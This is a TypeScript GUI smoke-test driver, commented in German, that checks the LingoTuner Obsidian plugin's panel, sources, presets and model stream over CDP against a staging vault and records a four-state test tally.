/**
 * GUI-Smoke — faehrt die Pruefpunkte aus docs/internal/SMOKE.md gegen ein LAUFENDES Obsidian (CORE-TEST-02 b).
 *
 * Der Lauf misst zwei Haelften: A/B ohne Modell (Panel, Quellen, Guards) und C mit Modell
 * (Stream + Ausgaenge). C wird UEBERSPRUNGEN und benannt, wenn auf :1234 kein Endpunkt
 * antwortet — nie still gruen (CORE-TEST-19).
 *
 * ## Zweitinstanz (der richtige Ort fuer diesen Lauf — eigenes Profil, eigener Port, Pflicht-`--port`)
 *
 * Der Treiber startet keine Instanz und kennt kein `--launch`: er haengt sich an die laufende auf `--port`. Start, Profil, `.asar`, fremdes `HOME` und Beenden der eigenen
 * PID macht `tools/obsidian-cdp/messlauf.sh` (README dort § Messlauf in einem Aufruf, gemessen 2026-11-14 an diesem Treiber: 79 gruen · 0 rot · 1 uebersprungen · 0 nichts
 * gemessen von 80). `--setup` (Vault aus fixtures/vault/, deployt auch ../llm-lab) ruft das Skript selbst. Aus dem Plugin-Ordner:
 *
 *   export REPO=lingotuner PORT=<port> \
 *     && python3 ~/.claude/hooks/obsidian-cdp-lock.py acquire --label lingotuner --intent "GUI-Smoke" --exclusive focus --port <port> --ttl 900 \
 *     && ../../tools/obsidian-cdp/messlauf.sh
 *
 * Abschnitt C laeuft gegen den zentralen LLM-Stub; `--model <id>` faehrt echt gegen :1234 (dann `SMOKE_ARGS="--model <id>"`).
 *
 * Vertrauensdialog und Restricted Mode eines frischen Profils erledigt der Treiber selbst
 * (`bereiteInstanzVor`); je Messlauf ein frischer Prozess, der erste Lauf nach der Profilanlage ist
 * ein Aufwaermlauf. Es gibt keinen Standardport: ohne `--port` bricht der Treiber mit Exit 2 ab.
 *
 * ## Bilanz
 *
 * Vier Zustaende (CORE-TEST-19): gruen · rot · uebersprungen · nichts gemessen. `PUNKTE` ist der
 * Nenner. „Uebersprungen" heisst nur: in dieser Lage nicht anwendbar (`prefers-reduced-motion`,
 * per Hand abgedeckte Markierung). Fehlt die Vorbedingung (kein Modell, Quelle nicht waehlbar,
 * Messung abgebrochen), ist der Punkt „nichts gemessen" und der Lauf endet mit Exit 1.
 *
 * Der Lock ist die Eintrittskarte des Guards (auch fuer die Zweitinstanz); `release` gehoert direkt
 * hinter den Lauf. Die regulaere Instanz wird nicht angefasst — beendet wird die Zweitinstanz ueber
 * ihre PID, nie ueber `pkill`/`killall`/`quit app`.
 *
 * Gemessen wird im eigenen Staging-Vault (`$STAGING_VAULTS_DIR/lingotuner`, aufgeloest ueber
 * `stagingVaultDir()`), nie im Arbeits-Vault. Wo dieses Verzeichnis liegt, sagt die Umgebung —
 * hier steht nur die Variable, nie ihr Wert (CORE-META-14; ein Beispielwert in der Doku ist ein
 * zweiter Ort und gabelt die Konvention). Der Ort selbst: obsidian-plugins/AGENTS.md
 * § Staging-Vaults.
 *
 * Typen: `tsconfig.scripts.json` (im `gate` ueber `npm run typecheck:scripts`).
 */
import { copyFileSync, existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { cwd } from "node:process";

import { fakeManagerAendereMit as fakeManagerAendere } from "../../../tools/obsidian-cdp/fake-manager.js";
import { Cdp, attachTo, beimAbbruch, bereiteInstanzVor, clickReal, closeExtraLeaves, entferneFakeManager, installFakeManager as installZentralFakeManager, istAbgebrochen, leseEinstellungen, notices, oeffneBereich, oeffnePluginEinstellungen, openExisting, pollUntil, requireVisible, schliesseEinstellungen, setPluginSetting } from "../../../tools/obsidian-cdp/cdp.js";
import { startLlmStub, type AntwortSpec } from "../../../tools/obsidian-cdp/llm-stub.js";
import { entferneFakeKoda, installFakeKoda, klickeKodaKnopf, leseKodaKnopf, versteckeKoda } from "../../../tools/obsidian-cdp/fake-koda.js";
import { messeFolge, zeichneFolge } from "../../../tools/obsidian-cdp/folge.js";
import { gegenprobeErreichbarkeit, gegenprobeFokus, messeDenkblockKopierbar, messeErreichbarkeit, messeFokusErhalt, messeFokusFenster, mitHoehe, zeichneDenkblock, zeichnePflicht, fokusAufraeumSkript, type PflichtBilanz, type PflichtTeilurteil } from "../../../tools/obsidian-cdp/pflichtpunkte.js";
import { createBilanz, parseArgs, runDriver } from "../../../tools/obsidian-cdp/bilanz.js";
import { boxAround, capture } from "../../../tools/obsidian-cdp/shot.js";
import { buildVault, requireEigenerBuild, stagingVaultDir } from "../../../tools/obsidian-cdp/vault.js";
import { lehneLaunchAb } from "../../../tools/obsidian-cdp/zweitinstanz.js";

const REPO_NAME = "lingotuner";
const PLUGIN_ID = "lingotuner";
const VIEW_TYPE = "lingotuner-panel";
const REPO_ROOT = cwd();
const FIXTURE_DIR = join(REPO_ROOT, "fixtures/vault");
const NOTE = "Mail-Entwurf.md";
/** Endpunkt fuer Abschnitt C: mit `--model` der echte Server auf :1234, sonst die URL des zentralen Stubs (`pruefeLauf` setzt sie). */
let ENDPOINT = "http://127.0.0.1:1234";
const LOGBOOK_FOLDER = "LingoTuner";
/** Renderer-Ausdruck: die Sitzung des Panels. Seit dem Kit-Rahmen (Welle 37) haelt sie der Halter im Plugin (`host`), nicht die Ansicht; die Runden liegen in `.rounds.rounds`. */
const SITZUNG = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].host.session()`;
/** Renderer-Ausdruck: der Schreibweg-Knopf mit dieser (englischen) Beschriftung, `null` wenn es ihn nicht gibt. Der Rahmen gibt den Wegen keine eigene Klasse. */
const weg = (label: string): string => `[...document.querySelectorAll(".okit-prompt-panel-accept")].find((b) => b.textContent === ${JSON.stringify(label)}) ?? null`;
// Task 5 (Pilot LLM Endpoint Manager): der Manager-Abschnitt (M1-M3) ist optional und
// braucht weder das echte Manager-Plugin noch einen echten LLM-Server — Muster aus
// llm-endpoint-manager/scripts/gui-smoke.ts (Fake-HTTP-Server, koda-agent-Herkunft) und
// obsidian-kit/src/pure/endpoint-source.ts (LlmEndpointManagerApi-Form).
const MANAGER_PLUGIN_ID = "llm-endpoint-manager";
const LAB_PLUGIN_ID = "llm-lab";
const MANAGER_DEFAULT_MODEL = "smoke-manager-model";
// M3-Nacharbeit (Fix-Runde, 2026-09-15): der lokale Fallback-Teil von M3 braucht einen ZWEITEN
// Fake-Server, unabhaengig vom Manager-Fake — sonst haengt M3 an einem echten LM-Studio-Server
// auf :1234 (Umgebungssache, siehe C1) und ist bei fehlendem Modell dort "uebersprungen" statt
// tatsaechlich geprueft. Eigener Modellname, damit ein Log eindeutig zeigt, welcher der beiden
// Fake-Server eine Anfrage sah.
const LOCAL_FALLBACK_MODEL = "smoke-local-model";

/** Soll-Liste aller Pruefpunkte = der Nenner der Bilanz (CORE-TEST-19), aus einem vollstaendigen
 *  Lauf abgeleitet. Ein Punkt, der hier steht und nie aufgezeichnet wird, zaehlt als „nichts
 *  gemessen"; ein Name, der hier fehlt, laesst `createBilanz` werfen (Abbruch, Exit 2). */
const PUNKTE = [
  "A1 Plugin geladen",
  "A2 Befehle registriert",
  "A3 Panel oeffnet",
  "A4 Ribbon-Knopf und Tab tragen dasselbe eigene Icon",
  "B1 drei Quellen-Chips",
  "B2 vier Regler",
  "B3 vier Preset-Chips",
  "B4 Notiz als Quelle erkannt",
  "B5 Noop: Senden bleibt frei, die Statuszeile nennt den Grund, kein Lauf",
  "B5b Sendeknopf heisst vor der ersten Runde Tune (nicht Refine this result)",
  "B6b Preset-Klick zeichnet Chip und Regler sofort neu",
  "B7 Preset zeigt (angepasst)",
  "B12 Preset speichern: der Kit-Dialog promptText fragt den Namen, der neue Chip steht danach in der Zeile",
  "B8 Textfeld-Quelle zeigt Textarea",
  "B10 Tippen ins Textfeld behaelt den Fokus",
  "B10b Gegenprobe: ein Neuzeichnen mit Fokusverlust macht B10 rot",
  "B9 Lesemodus blockiert die Quelle",
  "C5 is-checking animiert",
  "C11 Panel folgt dem Strom",
  "C11b Hochscrollen im Strom wird respektiert",
  "C11c Zurueck am Ende folgt das Panel wieder",
  "C1 Stream liefert Ergebnis",
  "B11 Tippen ueberlebt das Ende eines Laufs",
  "B11b Quelltextfeld ist im Lauf gesperrt (Station 3) und danach frei, mit unveraendertem Inhalt",
  "C2 Kopieren freigegeben",
  "C3 Notiz ersetzen fragt mit „Review changes“: Abbrechen schreibt nichts, Alles uebernehmen ersetzt den Body, Frontmatter bleibt, Schnappschuss liegt im Plugin-Ordner",
  "C4 Neue Notiz legt die Notiz im Ordner der Einstellung an, Inhalt ist das Ergebnis, sie oeffnet in einem neuen Tab, die Quellnotiz bleibt unberuehrt",
  "C12 Markierung ersetzen schreibt nur die markierte Spanne, Cmd+Z (echte Taste) im Editor nimmt es zurueck",
  "C6 Logbuch anlegen und anhaengen",
  "C7 Notiz ersetzen lehnt ab, wenn der Body seit dem Lauf geaendert wurde, und nennt den Grund",
  "C8 Gedanken-Block waehrend des Streams",
  "C8b Gedanken-Text waechst waehrend des Streams",
  "C8c Denkblock kopierbar: der Knopf legt den Denktext in die Zwischenablage, der Block klappt nicht um",
  "C8d Gegenprobe: lehnt die Zwischenablage ab, quittiert der Knopf nicht",
  "C9 jedes Bedienelement ist erreichbar (natuerliche Hoehe)",
  "C9b jedes Bedienelement ist erreichbar (kurzes Panel, 420 px)",
  "C9c Gegenprobe: ohne Rollbalken wird etwas unerreichbar",
  "C9d Quell-Textfeld und Regler erreichbar (Quelle Textfeld)",
  "C10 Verwerfen fragt nach und raeumt die Runden",
  "P1 Lauf ueberlebt das Schliessen des Panels: Statusleiste zeigt den Lauf, nach dem Wiederoeffnen steht das Ergebnis als Runde",
  "P2 Schliessen mit offener Runde fragt nach; Behalten laesst die Runde stehen",
  "P3 Befehl „Start tuning“ oeffnet das geschlossene Panel und startet den Lauf auf der Markierung",
  "K1 Antworttext im Panel ist markierbar (userSelect: text)",
  "K2 Modellprofil des Managers gilt fuer die Anfrage (temperature und max_tokens am Draht)",
  "K3 Abfrage aus der Antwort bleibt in der neuen Notiz Text",
  "K4 Cmd+Enter im Panel kommt am Feld an und sendet (echte Taste, nur macOS)",
  "K5 API-Schluessel bleibt bei seinem Server: nach geaenderter Adresse geht er nicht an den neuen",
  "K6 Die Zeile nennt den anderen Server; „Use it here too“ gibt den Schluessel dort frei",
  "M1 Settings zeigen den Manager statt der lokalen Liste",
  "M2 Lauf nutzt den Manager-Endpunkt und das Default-Modell",
  "M2b Manager-Lauf nutzt gewaehltes Modell, nicht den Endpunkt-Default (C1)",
  "M3 Manager aus → lokale Liste in Settings und im Lauf",
  "M4 Abgeschalteter Manager-Endpunkt: die Meldung nennt den Grund statt „kein Endpunkt“",
  "S1 Fake-Manager liefert den Apple-Endpunkt nur bei Opt-in",
  "S2 Dropdown zeigt „Apple Intelligence (on-device)“",
  "S3 Wahl → Quelle traegt transport shortcuts",
  "S4 Lauf oeffnet die shortcuts://-URL mit dem gefalteten Prompt",
  "S5 Zeitueberschreitung des Kurzbefehls zeigt die Kurzbefehl-Meldung",
  "H1 Die Hilfe-Zeile steht als erste Zeile im Tab, mit Text-Knopf und Icon-Knopf",
  "H2 Einstellungen: jedes Oeffnen zeigt den aktuellen Stand, ein bei geschlossenem Tab angelegtes Preset erscheint und verschwindet wieder",
  "H3 Einstellungen: ohne Endpunkt steht die Warnung an der Verbindung, mit Endpunkt verschwindet sie auf der offenen Seite",
  "L1 Ein Tunen erzeugt eine Lab-Aufzeichnung mit turnId (apiVersion 4)",
  "F1 Ohne CORS-Freigabe kommt das Ergebnis ueber den Fallback ohne Stream",
  "F2 Antwort bleibt nach dem Header aus: das Panel faellt nach der Frist in is-error, Abbrechen ist wieder verborgen",
  "V1 Token geht als Platzhalter an den Server, im Ergebnis steht das Original",
  "V2 Schluessel steht nicht mehr in data.json, der Server bekommt ihn trotzdem",
  "V3 Antwort mit Code-Block-Prozessor und Bild: die Vorschau zeigt beides als Text (neutralisiert), kein img, kein pre",
  "N1 Abschnitt Anfrage laesst sich aufklappen",
  "N2 Eigener Wert wird gesetzt und wieder zurueckgesetzt",
  "N3 Denk-Dropdown im Panel: eine Wahl wird gespeichert",
  "N4 Die Einstellung „Stufenwahl im Chat“ entfaellt, die Modellzeile zeigt die Stufen immer als Auswahl",
  "ML1 Modellzeile: eine Zeile im Panel, das Dropdown traegt „Automatisch“ und BEIDE Modelle, hat einen Namen, Neu laden sagt die Zahl an",
  "ML2 Modellzeile: der Wechsel wirkt, die naechste Anfrage am Endpunkt traegt das gewaehlte Modell",
  "ML3 Modellzeile: die Denk-Steuerung steht IN der Zeile, nicht in der Lauf-Zeile",
  "ML4 Modellzeile: waehrend eines Laufs gesperrt, danach wieder frei",
  "ML5 Modellzeile: Modellwechsel und Quellenwechsel zeichnen die Bedienteile neu, das Auftragsfeld bleibt dasselbe samt Text, der Quelltext bleibt",
  "ML6 Endpunktwechsel in den Einstellungen: die Stufenwahl der Modellzeile erscheint im offenen Panel ohne weitere Handlung (kein refresh())",
  "ML7 Modellzeile im Seitenleisten-Panel (unter 340 px Zeilenbreite): die Denkstufe ist auf ihr Zeichen gefaltet und der Modellname bleibt lesbar (Kit 0.77.1)",
  "GR1 Modellzeile mit Gruppen (obsidian-kit 0.89.0, Fake-Manager mit drei Endpunkten): ohne Manager keine Gruppe, mit Manager eine Gruppe je Endpunkt (der unerreichbare mit gesperrtem Hinweis), die Wahl unter dem zweiten Endpunkt bindet Endpunkt UND Modell",
  "GR2 Verwaiste Wahl: schaltet der Manager den gewaehlten Endpunkt ab, zeigt die Zeile den Grund mit Warnzeichen (strictChoice: keiner springt ein), die gespeicherte Wahl bleibt in der data.json und gilt wieder, sobald der Endpunkt zurueck ist",
  "GR3 Selbst-Abo: meldet der Manager eine Aenderung (Endpunkt entfernt), zeichnet die Zeile neu, auch wenn das Plugin Panel-Neuzeichnung und Modell-Neuladen nicht ausfuehrt",
  "R1 Runden-Zeile laeuft bei ~300 px nicht ueber",
  "R2 Rueckwahl: Klick auf die vorletzte Runde zeigt deren Ergebnis, die Zeile ist aktiv",
  "R3 Panel ragt bei ~230 px Sidebar-Breite nicht ueber den Rand",
  "T1 Gemma-Stub: das Denken ohne Oeffner steht nicht im Ergebnis",
  "T1b Gemma-Stub: das Denken steht im ausklappbaren Denkblock",
  "CL1 Fake-Manager mit Anbieter anthropic: der Endpunkt kommt nur mit Opt-in, das Plugin waehlt ihn",
  "CL2 Lauf gegen den Claude-Stub: Messages-API mit Schluessel, Ergebnis im Panel, Denken im Denkblock",
  "CL3 Fehler mitten im Strom: das Panel zeigt is-error mit der Meldung der API, das Teilergebnis bleibt",
  "G1 Altwert wandert in die Zeile, kein globales Modell in den Einstellungen",
  "G2 Panel-Modellwahl schreibt in die aktive Zeile, „Server waehlt“ leert sie",
  "LS1 Linkschutz: rohes HTML mit on*, ping, formaction, form, commandfor, popovertarget und label-for als Modellantwort wird weder im laufenden Strom noch in der Vorschau zu Elementen mit diesen Markern, sein Text bleibt lesbar; Gegenprobe: dasselbe HTML per innerHTML behaelt alle Marker",
  "KH1 ohne Koda kein Knopf In Koda weiterreden",
  "KH2 mit Fake-Koda nach der ersten Runde sichtbar",
  "KH3 Klick uebergibt das Gespraech an Koda, gesendet wird nichts",
  "KH4 nach Verwerfen verschwindet der Knopf",
] as const;

const bilanz = createBilanz({ punkte: PUNKTE });
function record(name: string, passed: boolean, detail: string): void {
  bilanz.record(name as (typeof PUNKTE)[number], passed, detail);
}
/** „In dieser Lage nicht anwendbar" (Systemeinstellung, per Hand abgedeckt) — zaehlt als uebersprungen. */
function skipped(name: string, reason: string): void {
  bilanz.skipped(name as (typeof PUNKTE)[number], reason);
}
/** Der Gegenstand wurde nicht erreicht (Vorbedingung fehlt, Messung abgebrochen, kein Modell) —
 *  „nichts gemessen", Exit 1. Vorher stand das als „uebersprungen" da und liess den Lauf gruen enden. */
function nichtGemessen(name: string, reason: string): void {
  bilanz.unmeasured(name as (typeof PUNKTE)[number], reason);
}
const aufgezeichnet = (name: string): boolean => bilanz.eintraege().some((p) => p.name === name);

const q = (s: string): string => JSON.stringify(s);

/** Einstellungen des Plugins VOR der ersten Mutation (JSON), damit `zustandZurueck` sie im Normalweg und beim Abbruch
 *  zurueckschreibt — der Lauf soll die Einstellungen des Wirts nicht behalten. `null` = noch nicht gelesen. */
let einstellungenVorher: string | null = null;

/** Ergebnisse immer als Objekt: CDP kann null nicht von undefined unterscheiden. */
async function count(cdp: Cdp, selector: string): Promise<number> {
  return (await cdp.evaluate<{ n: number }>(`return { n: document.querySelectorAll(${q(selector)}).length };`)).n;
}
async function text(cdp: Cdp, selector: string): Promise<string | null> {
  return (await cdp.evaluate<{ t: string | null }>(`const el = document.querySelector(${q(selector)}); return { t: el ? el.textContent.trim() : null };`)).t;
}
async function disabled(cdp: Cdp, selector: string): Promise<boolean | null> {
  return (await cdp.evaluate<{ d: boolean | null }>(`const el = document.querySelector(${q(selector)}); return { d: el ? el.disabled : null };`)).d;
}
async function hasClass(cdp: Cdp, selector: string, cls: string): Promise<boolean> {
  return (await cdp.evaluate<{ h: boolean }>(`const el = document.querySelector(${q(selector)}); return { h: !!el && el.classList.contains(${q(cls)}) };`)).h;
}

function setupVault(): void {
  const vaultDir = stagingVaultDir(REPO_NAME);
  const log = buildVault({ repoRoot: REPO_ROOT, vaultDir, fixtureDir: FIXTURE_DIR, pluginId: PLUGIN_ID });
  console.log(`Staging-Vault gebaut: ${vaultDir}`);
  for (const l of log) console.log(`  · ${l}`);
  // `buildVault` entfernt data.json absichtlich (Auslieferungszustand). Der Lauf soll aber
  // gegen einen BENANNTEN Endpunkt fahren und nicht gegen einen Default, der sich aendern
  // kann — deshalb wird die Fixture-Fassung danach hineingelegt.
  const quelle = join(FIXTURE_DIR, "plugin-data.json");
  if (existsSync(quelle)) {
    copyFileSync(quelle, join(vaultDir, ".obsidian", "plugins", PLUGIN_ID, "data.json"));
    console.log("  · Plugin-Einstellungen aus fixtures/vault/plugin-data.json gesetzt");
  }
  deployLab(vaultDir);
  console.log("\nDen Vault in der Zweitinstanz registrieren (Rezept im Dateikopf) und dann:");
  console.log("  npm run smoke:gui -- --port 9341");
}

/** Optional: llm-lab (Geschwister-Repo im Dach) in den Staging-Vault legen, damit Abschnitt L die
 *  Aufzeichnung messen kann. Fehlt ../llm-lab/main.js, bleibt L "uebersprungen" — nie still gruen. */
function deployLab(vaultDir: string): void {
  const quelle = join(REPO_ROOT, "..", "llm-lab");
  if (!existsSync(join(quelle, "main.js"))) { console.log("  · llm-lab nicht gebaut (../llm-lab/main.js fehlt) — Abschnitt L wird uebersprungen"); return; }
  const ziel = join(vaultDir, ".obsidian", "plugins", LAB_PLUGIN_ID);
  mkdirSync(ziel, { recursive: true });
  for (const f of ["main.js", "manifest.json", "styles.css"]) if (existsSync(join(quelle, f))) copyFileSync(join(quelle, f), join(ziel, f));
  const listeDatei = join(vaultDir, ".obsidian", "community-plugins.json");
  const liste = existsSync(listeDatei) ? (JSON.parse(readFileSync(listeDatei, "utf8")) as string[]) : [];
  if (!liste.includes(LAB_PLUGIN_ID)) liste.push(LAB_PLUGIN_ID);
  writeFileSync(listeDatei, JSON.stringify(liste, null, 2));
  console.log("  · llm-lab als zweites Plugin deployt (Abschnitt L)");
}

async function endpointReachable(): Promise<boolean> {
  return (await modelle()).length > 0;
}

/** Die Modell-Ids des Endpunkts. Leer = nicht erreichbar oder keine geladen. */
async function modelle(): Promise<string[]> {
  try {
    const ctrl = new AbortController();
    const timer = setTimeout(() => ctrl.abort(), 3000);
    const r = await fetch(`${ENDPOINT}/v1/models`, { signal: ctrl.signal });
    clearTimeout(timer);
    if (!r.ok) return [];
    const j = (await r.json()) as { data?: Array<{ id?: string }> };
    return (j.data ?? []).map((m) => m.id ?? "").filter((id) => id !== "");
  } catch { return []; }
}

/** Einen Quellen-Chip waehlen und BELEGEN, dass er aktiv wurde.
 *
 *  Der erste Klick nach dem Oeffnen des Panels geht regelmaessig ins Leere: `clickReal`
 *  misst die Bildschirmkoordinate vor dem Klick, und die rechte Sidebar bewegt sich zu
 *  diesem Zeitpunkt noch (revealLeaf animiert). Der Klick landet dann neben dem Chip, die
 *  Quelle bleibt auf "Markierung" stehen — und der nachfolgende Pruefpunkt liest das als
 *  „Zeile bleibt blockiert", also als Plugin-Defekt. Gemessen 2026-09-07 im ersten Lauf
 *  gegen die Zweitinstanz: B4 und B6 rot, unmittelbar danach aus gesetztem Layout gruen.
 *
 *  Wiederholt wird deshalb die MUTATION, nicht die Aussage: gelingt der Klick auch nach
 *  drei Versuchen nicht, ist das ein Befund und wird als solcher gemeldet. Die Zahl der
 *  Versuche steht im Detailtext, damit ein „ging erst beim dritten Mal" nicht unsichtbar
 *  bleibt. */
async function waehleQuelle(cdp: Cdp, index: number): Promise<string> {
  for (let versuch = 1; versuch <= 3; versuch += 1) {
    await clickReal(cdp, `document.querySelectorAll(".lt-sources .okit-segmented-btn")[${index}]`);
    const aktiv = await pollUntil<{ ok: boolean }>(
      cdp,
      `const b = document.querySelectorAll(".lt-sources .okit-segmented-btn")[${index}]; return b && b.classList.contains("is-active") ? { ok: true } : null;`,
      2000,
      200,
    );
    if (aktiv !== null) return versuch === 1 ? "" : ` (Chip erst im ${versuch}. Anlauf aktiv)`;
  }
  return " (Chip wurde nach 3 Klicks NICHT aktiv)";
}

/** Ausgangszustand herstellen: Layout leer, Regler neutral.
 *
 *  Beides ueberlebt sonst den Lauf. `lastDials` wird bei jeder Reglerbewegung nach
 *  data.json gespeichert — B5 („alle Regler 0 sperren Tunen") misst beim ZWEITEN Lauf
 *  also den Rest des ersten und ist rot, ohne dass sich am Plugin etwas geaendert haette.
 *  Das Fixture setzt den Startwert, aber nur beim `--setup`; eine laufende Instanz haelt
 *  ihre Einstellungen im Speicher und schreibt sie darueber. Vorher merkt sie sich die
 *  Einstellungen (`einstellungenVorher`), die `zustandZurueck` in `main()` zurueckschreibt. */
async function setzeAusgangszustand(cdp: Cdp): Promise<void> {
  einstellungenVorher = (await cdp.evaluate<{ s: string }>(`return { s: JSON.stringify(app.plugins.plugins[${q(PLUGIN_ID)}].settings) };`)).s;
  await cdp.evaluate(`
    app.workspace.detachLeavesOfType(${q(VIEW_TYPE)});
    app.workspace.detachLeavesOfType("markdown");
    await new Promise((r) => setTimeout(r, 400));
    return { ok: true };
  `);
  await setPluginSetting(cdp, PLUGIN_ID, "lastDials", { directness: 0, context: 0, social: 0, semantics: 0 });
}

/** Vor Abschnitt A: sind die Plugin-Stile geladen? Ein Lauf ohne `styles.css` (gesehen 2026-12-05) meldete sonst nur einzelne Layout-Punkte rot (C5, ML7, R3).
 *  Gemessen an den geladenen Regeln, nicht an der Datei im Vault: die lag damals byte-gleich da. */
async function requirePluginStile(cdp: Cdp): Promise<void> {
  const da = await pollUntil<{ ok: boolean }>(
    cdp,
    `return [...document.styleSheets].some((s) => { try { return [...s.cssRules].some((r) => r.selectorText?.includes(".okit-prompt-panel")); } catch { return false; } }) ? { ok: true } : null;`,
    5000,
    200,
  );
  if (!da) throw new Error("Plugin-Stile nicht geladen (keine Regel .okit-prompt-panel nach 5 s): jeder Layout-Punkt waere gegenstandslos.");
  console.log("  Plugin-Stile geladen");
}

async function pruefeGrundlage(cdp: Cdp, vaultName: string): Promise<void> {
  console.log("\nA · Grundlage");
  // Frisches Profil: Vertrauensdialog bestaetigen, Restricted Mode aufheben, Plugins laden (jede
  // Einzelpruefung gibt dort Entwarnung, nur `plugins` ist leer). Wirft nicht; der Hinweis kommt in A1.
  const instanz = await bereiteInstanzVor(cdp, { pluginIds: [PLUGIN_ID, LAB_PLUGIN_ID], nurVault: REPO_NAME, sprache: "en" });
  const geladen = (await cdp.evaluate<{ g: boolean }>(`return { g: Boolean(app.plugins.plugins[${q(PLUGIN_ID)}]) };`)).g;
  const frei = instanz.hinweis;
  record("A1 Plugin geladen", geladen, geladen ? `Vault ${vaultName} (${frei})` : `app.plugins.plugins.${PLUGIN_ID} fehlt — ${frei}`);
  if (!geladen) throw new Error("Ohne geladenes Plugin ist jeder weitere Punkt gegenstandslos.");
  await requirePluginStile(cdp);

  const cmds = (await cdp.evaluate<{ c: string[] }>(`return { c: ["open-panel","tune-selection"].filter((id) => Boolean(app.commands.commands[${q(PLUGIN_ID)} + ":" + id])) };`)).c;
  record("A2 Befehle registriert", cmds.length === 2, cmds.join(", ") || "keiner");

  await setzeAusgangszustand(cdp);
  await cdp.evaluate(`app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)}); return { ok: true };`);
  const panel = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-panel") ? { ok: true } : null;`, 10_000, 300);
  record("A3 Panel oeffnet", panel !== null, panel !== null ? "Leaf mit .lt-panel" : `kein .lt-panel; Leaves: ${(await cdp.evaluate<{ n: number }>(`return { n: app.workspace.getLeavesOfType(${q(VIEW_TYPE)}).length };`)).n}`);
  // A4: ein Name an einem Ort (`PANEL_ICON`) — Ribbon und Tab muessen dasselbe SVG zeigen, und es darf nicht das Icon der
  // Schwester-Plugins (settings-assistant, koda-agent) sein. Erwartet wird, was die Ansicht selbst als Icon nennt.
  const icons = await cdp.evaluate<{ erwartet: string; ribbon: string | null; tab: string | null }>(`
    const view = app.workspace.getLeavesOfType(${q(VIEW_TYPE)})[0]?.view;
    const lucide = (el) => { const c = [...(el?.querySelector("svg")?.classList ?? [])].find((x) => x.startsWith("lucide-")); return c ?? null; };
    return {
      erwartet: view?.getIcon?.() ?? "",
      ribbon: lucide(document.querySelector('.side-dock-ribbon-action[aria-label="LingoTuner"]')),
      tab: lucide(document.querySelector('.workspace-tab-header[data-type=${q(VIEW_TYPE)}] .workspace-tab-header-inner-icon')),
    };
  `);
  const soll = `lucide-${icons.erwartet}`;
  record(
    "A4 Ribbon-Knopf und Tab tragen dasselbe eigene Icon",
    icons.erwartet !== "" && icons.erwartet !== "sliders-horizontal" && icons.ribbon === soll && icons.tab === soll,
    `Ansicht: „${icons.erwartet}“ · Ribbon: ${icons.ribbon ?? "(kein SVG)"} · Tab: ${icons.tab ?? "(kein SVG)"}`,
  );
}

/** Die Bilanz, wie der Baustein `pflichtpunkte` sie braucht (`zeichnePflicht`). */
const pflichtBilanz: PflichtBilanz = {
  record: (name, passed, detail) => record(name, passed, detail ?? ""),
  unmeasured: (name, grund) => nichtGemessen(name, grund),
};

async function pruefePanel(cdp: Cdp): Promise<void> {
  console.log("\nB · Panel ohne Modell");
  record("B1 drei Quellen-Chips", (await count(cdp, ".lt-sources .okit-segmented-btn")) === 3, `${await count(cdp, ".lt-sources .okit-segmented-btn")} Chips`);
  record("B2 vier Regler", (await count(cdp, ".lt-dial-input")) === 4, `${await count(cdp, ".lt-dial-input")} range-Inputs`);
  record("B3 vier Preset-Chips", (await count(cdp, ".lt-preset-chip")) === 4, `${await count(cdp, ".lt-preset-chip")} Chips`);

  // Notiz oeffnen, Quelle "Aktive Notiz" waehlen → Bereitschaftszeile traegt die Zeichenzahl.
  // Frisch gestartete Instanz: erst oeffnen, wenn der Vault-Index die Notiz kennt. Geoeffnet wird ueber den gemeinsamen Helfer
  // (ein neues Blatt per getLeaf(true) blieb am 2026-12-24 mit 1.16.2 leer).
  await pollUntil<{ ok: boolean }>(cdp, `return app.vault.getAbstractFileByPath(${q(NOTE)}) ? { ok: true } : null;`, 15_000, 300);
  await cdp.evaluate(`window.__fehler = []; if (!window.__fehlerFang) { window.__fehlerFang = true; const alt = console.error.bind(console); console.error = (...x) => { window.__fehler.push(x.map((y) => String(y?.stack ?? y)).join(" ").slice(0, 600)); alt(...x); }; window.addEventListener("unhandledrejection", (e) => window.__fehler.push("unhandled " + String(e.reason?.stack ?? e.reason).slice(0, 600))); window.addEventListener("error", (e) => window.__fehler.push("error " + String(e.error?.stack ?? e.message).slice(0, 600))); } return { ok: true };`);
  if (!(await openExisting(cdp, NOTE, "source"))) console.log("  Notiz nicht sichtbar geoeffnet (openExisting false)", JSON.stringify(await cdp.evaluate(`const l = app.workspace.getMostRecentLeaf(app.workspace.rootSplit); return { typ: l?.view.getViewType() ?? null, datei: l?.view.file?.path ?? null, text: (l?.view.containerEl.textContent ?? "").slice(0, 200), aktiv: app.workspace.getActiveFile()?.path ?? null, fehler: window.__fehler };`)));
  await cdp.evaluate(`app.workspace.trigger("active-leaf-change"); return { ok: true };`);
  const klick4 = await waehleQuelle(cdp, 1);
  const line = await pollUntil<{ t: string }>(cdp, `const el = document.querySelector(".lt-source-line"); return el && !el.classList.contains("is-blocked") ? { t: el.textContent } : null;`, 5000, 250);
  record("B4 Notiz als Quelle erkannt", line !== null && /\d+/.test(line.t), `${line?.t ?? "Zeile bleibt blockiert"}${klick4}`);

  // Noop (seit dem Kit-Rahmen, Welle 37): alle Regler 0 + keine Anmerkung → Senden bleibt frei, der Lauf meldet den Grund in der
  // Statuszeile und fragt kein Modell (`createTuneRun`, Entscheidung der Planung „f) nichts zu tun“). Gemessen: Knopf frei, nach dem Klick
  // steht der Noop-Text in `.okit-prompt-panel-status`, und die Sitzung hat keine Runde.
  const noopFrei = (await disabled(cdp, ".okit-prompt-panel-send")) === false;
  await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
  const noop = await pollUntil<{ t: string; runden: number }>(cdp, `
    const s = document.querySelector(".okit-prompt-panel-status");
    const t = s ? s.textContent : "";
    return /nothing to change|nichts zu/i.test(t) ? { t, runden: ${SITZUNG}.rounds.rounds.length } : null;
  `, 5000, 200);
  record("B5 Noop: Senden bleibt frei, die Statuszeile nennt den Grund, kein Lauf", noopFrei && noop !== null && noop.runden === 0,
    noop === null ? `Senden frei=${noopFrei}, Statuszeile: „${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}“` : `Senden frei=${noopFrei}, Statuszeile „${noop.t.trim()}“, Runden ${noop.runden}`);
